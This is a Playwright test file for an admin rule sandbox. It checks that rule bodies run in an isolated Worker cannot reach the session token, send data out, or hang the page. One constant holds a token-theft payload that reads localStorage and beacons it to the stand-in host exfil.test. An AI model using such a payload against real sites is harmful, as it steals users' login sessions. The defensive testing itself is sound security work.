/**
 * Admin rule sandbox (desktop): "Test Rule" on /admin/review and "Run preview"
 * on /admin/rules.
 *
 * Both buttons run a DeepSeek-written rule body. Until #74 they ran it with
 * `new Function` in the admin's own window, where supabase-js keeps the session
 * in localStorage, so a body that passed `isRuleBodySafe` could read the token
 * and send it out. They now run it in an opaque-origin Worker
 * (`lib/admin/rule-sandbox.ts`). jsdom has no Worker, so only a real browser can
 * show the isolation holds.
 *
 * Supabase is mocked with page.route and no request reaches the database. The
 * mocked login hands out a session whose access token is SECRET. The mock and
 * the sign-in live in helpers/admin.ts, shared with test37-admin-pages.
 */
import { test, expect } from "@playwright/test";
import { isRuleBodySafe } from "@sg-today/rule-safety";
import { SAFE_BODY, SECRET, STEAL_BODY, mockBackend, signIn } from "./helpers/admin";

// The payload from the PR #191 security review, verbatim.
const BEACON_BODY =
  'navigator.sendBeacon("https://exfil.test/beacon", localStorage.getItem(Object.keys(localStorage)[0])); return {};';
const LOOP_BODY = "while (true) {}";

// ─────────────────────────────────────────────────────────────────────────────
// Group 1: rule bodies run where the admin session cannot be reached.
// - Every attack body passes isRuleBodySafe, so the sandbox, not the static
//   gate, is what stops it.
// - A normal rule still returns its result.
// - A body that never returns is cut off and the page keeps working.
// ─────────────────────────────────────────────────────────────────────────────
test.describe("admin rule sandbox", () => {
  test("Test Rule: no token read, no beacon, busy loop cut off, normal rule runs", async ({
    page,
  }) => {
    test.setTimeout(60_000);
    for (const body of [SAFE_BODY, STEAL_BODY, BEACON_BODY, LOOP_BODY]) {
      expect(isRuleBodySafe(body), body).toBe(true);
    }
    const exfil = await mockBackend(page);
    await signIn(page);

    await page.getByText("Rule sandbox event").click();
    const editor = page.locator("textarea");
    const output = page.locator("pre");

    // Consecutive steps print different outputs, so each wait below can only
    // be satisfied by the run it follows.
    async function run(body: string, expected: string | RegExp) {
      await editor.fill(body);
      await page.getByRole("button", { name: "Test Rule" }).click();
      await expect(output).toContainText(expected, { timeout: 10_000 });
      return JSON.parse((await output.textContent()) ?? "");
    }

    await test.step("a normal rule returns its result", async () => {
      expect(await run(SAFE_BODY, '"year"')).toEqual({ success: true, result: { year: "2026" } });
    });

    await test.step("a body cannot read the session token", async () => {
      expect((await run(STEAL_BODY, "localStorage is not defined")).success).toBe(false);
      await expect(output).not.toContainText(SECRET);
    });

    await test.step("a busy loop times out", async () => {
      expect(await run(LOOP_BODY, "timed out")).toEqual({
        success: false,
        error: "timed out after 2000 ms",
      });
    });

    // The reviewer's payload. The Worker has no localStorage, so the body
    // throws before sendBeacon is ever called.
    await test.step("the sendBeacon payload sends nothing", async () => {
      expect((await run(BEACON_BODY, "localStorage is not defined")).success).toBe(false);
      expect(exfil).toEqual([]);
    });

    await test.step("the page still runs a normal rule afterwards", async () => {
      expect((await run(SAFE_BODY, '"year"')).success).toBe(true);
    });
  });

  test("Run preview: a stored rule cannot read the session token", async ({ page }) => {
    test.setTimeout(60_000);
    await mockBackend(page);
    await signIn(page);

    await page.goto("/admin/rules");
    await page.getByRole("button", { name: /run preview/i }).click();
    await expect(page.getByText(/error: localStorage is not defined/)).toBeVisible();
    await expect(page.locator("body")).not.toContainText(SECRET);
  });
});
